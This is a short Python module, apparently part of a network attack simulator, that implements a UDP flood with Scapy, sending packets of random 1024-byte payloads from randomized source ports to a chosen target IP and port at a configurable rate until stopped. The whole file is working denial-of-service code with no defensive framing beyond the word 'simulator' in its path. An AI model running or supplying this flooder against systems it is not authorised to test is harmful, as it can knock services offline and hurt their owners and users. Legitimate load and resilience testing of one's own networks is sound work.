"""
simulator/udp_flood.py
UDP flood using Scapy raw packets.
Requires root/administrator privileges.
"""

import threading
import time
import random

try:
    from scapy.all import IP, UDP, Raw, send
    SCAPY_OK = True
except ImportError:
    SCAPY_OK = False


def run(target: str, port: int, rate: int, duration: int, stop_event: threading.Event):
    """
    Sends UDP packets with random payloads to target at ~rate pps.
    """
    if not SCAPY_OK:
        print("[UDP Flood] ⚠ Scapy not installed. Run: pip install scapy")
        return

    if duration > 0:
        threading.Timer(duration, stop_event.set).start()

    interval = 1.0 / max(rate, 1)
    sent = 0
    payload_pool = [bytes(random.getrandbits(8) for _ in range(1024)) for _ in range(20)]
    print(f"[UDP Flood] 🔴 Target={target}:{port} rate={rate}pps")

    while not stop_event.is_set():
        pkt = (
            IP(dst=target)
            / UDP(sport=random.randint(1024, 65535), dport=port)
            / Raw(load=random.choice(payload_pool))
        )
        send(pkt, verbose=False)
        sent += 1
        if sent % 500 == 0:
            print(f"[UDP Flood] Sent {sent} UDP packets")
        time.sleep(interval)
